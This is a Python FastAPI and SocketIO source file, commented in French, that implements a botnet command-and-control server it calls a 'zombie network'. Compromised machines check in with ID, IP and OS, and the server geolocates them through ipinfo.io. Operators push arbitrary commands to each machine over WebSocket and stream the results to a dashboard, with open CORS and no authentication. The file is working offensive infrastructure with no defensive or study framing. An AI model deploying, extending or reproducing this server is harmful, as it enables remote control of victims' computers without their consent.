import asyncio
from fastapi import FastAPI, WebSocket, WebSocketDisconnect, HTTPException
from typing import Dict, Optional
from pydantic import BaseModel
import time
import json
import requests
import threading
import socketio
from starlette.middleware import Middleware
from starlette.middleware.cors import CORSMiddleware

# Initialiser le serveur FastAPI
middleware = [
    Middleware(CORSMiddleware, allow_origins=["*"], allow_credentials=True, allow_methods=["*"], allow_headers=["*"])
]

app = FastAPI(middleware=middleware)

# Initialiser le serveur SocketIO
sio = socketio.AsyncServer(async_mode="asgi", cors_allowed_origins="*")

# Combiner les applications FastAPI et SocketIO
app_sio = socketio.ASGIApp(sio, app)

# Dictionnaire pour garder une trace des zombies connectés
zombies = {}
zombies_connections: Dict[str, WebSocket] = {}
lock = threading.Lock()  # Verrou pour éviter des accès concurrents au dictionnaire


class ZombieInfo(BaseModel):
    id: str
    ip: Optional[str] = "N/A"
    os: Optional[str] = "N/A"


@app.get("/")
async def root():
    return {"message": "Bienvenue dans le Réseau Zombie"}


@app.post("/check_in")
async def check_in(zombie_info: ZombieInfo):
    zombie_id = zombie_info.id
    ip = zombie_info.ip
    geolocation = {}

    # Géolocalisation
    if ip and ip != "N/A":
        try:
            response = requests.get(f"https://ipinfo.io/{ip}/json", timeout=5)
            if response.status_code == 200:
                geo_data = response.json()
                geolocation = {
                    "latitude": float(geo_data.get("loc", "0,0").split(",")[0]),
                    "longitude": float(geo_data.get("loc", "0,0").split(",")[1]),
                    "city": geo_data.get("city", "Unknown"),
                    "country": geo_data.get("country", "Unknown"),
                }
        except requests.exceptions.RequestException as e:
            geolocation = {"error": f"Erreur de géolocalisation : {e}"}

    # Enregistrement du zombie
    with lock:
        zombies[zombie_id] = {
            "ip": ip,
            "os": zombie_info.os,
            "geolocation": geolocation,
            "last_seen": time.time(),
            "commands": zombies[zombie_id]["commands"] if zombie_id in zombies else [],
        }
    return {"status": "vérifié", "zombie_id": zombie_id}


class CommandRequest(BaseModel):
    command: str


@app.post("/send_command/{zombie_id}")
async def send_command(zombie_id: str, request: CommandRequest):
    if zombie_id not in zombies_connections:
        raise HTTPException(status_code=404, detail="Zombie non trouvé ou non connecté")

    websocket = zombies_connections[zombie_id]
    await websocket.send_text(request.command)
    return {"status": "commande envoyée", "zombie_id": zombie_id, "command": request.command}


@app.websocket("/ws/dashboard")
async def websocket_dashboard(websocket: WebSocket):
    await websocket.accept()
    print("Dashboard WebSocket connecté")
    try:
        while True:
            # Envoyer toutes les 30 secondes l'état des zombies pour le rafraîchissement en temps réel
            zombies_info = json.dumps(zombies)
            await websocket.send_text(zombies_info)
            await asyncio.sleep(30)
    except WebSocketDisconnect:
        print("Dashboard déconnecté")


# Endpoint pour obtenir l'état des zombies
@app.get("/zombies")
async def get_zombies():
    if not zombies:
        return {"message": "Aucun zombie connecté"}
    # Retourne la liste des zombies et leurs informations
    return zombies


@app.websocket("/ws/{zombie_id}")
async def websocket_endpoint(websocket: WebSocket, zombie_id: str):
    await websocket.accept()
    zombies_connections[zombie_id] = websocket

    # Initialise les données du zombie s'il n'existe pas déjà
    with lock:
        if zombie_id not in zombies:
            zombies[zombie_id] = {
                "ip": "N/A",
                "os": "N/A",
                "geolocation": {},
                "last_seen": time.time(),
                "commands": [],
            }

    try:
        while True:
            data = await websocket.receive_text()
            with lock:
                # Mettre à jour last_seen à chaque message reçu
                zombies[zombie_id]["last_seen"] = time.time()

                if data.startswith("result:"):
                    zombies[zombie_id]["last_result"] = data[len("result:"):].strip()
                    print(f"Résultat de commande reçu pour {zombie_id}: {zombies[zombie_id]['last_result']}")
                    # Émettre le résultat au tableau de bord via SocketIO
                    await sio.emit('update_result', {
                        "zombie_id": zombie_id,
                        "result": zombies[zombie_id]["last_result"]
                    })
                elif data.startswith("check_in:"):
                    _, json_data = data.split(":", 1)
                    zombie_info = json.loads(json_data)
                    zombies[zombie_id].update(zombie_info)
                else:
                    print(f"Message inconnu : {data}")
    except WebSocketDisconnect:
        print(f"Zombie {zombie_id} déconnecté")
        with lock:
            if zombie_id in zombies_connections:
                del zombies_connections[zombie_id]

# Pour exécuter l'application
if __name__ == "__main__":
    import uvicorn
    uvicorn.run(app_sio, host="0.0.0.0", port=8000)
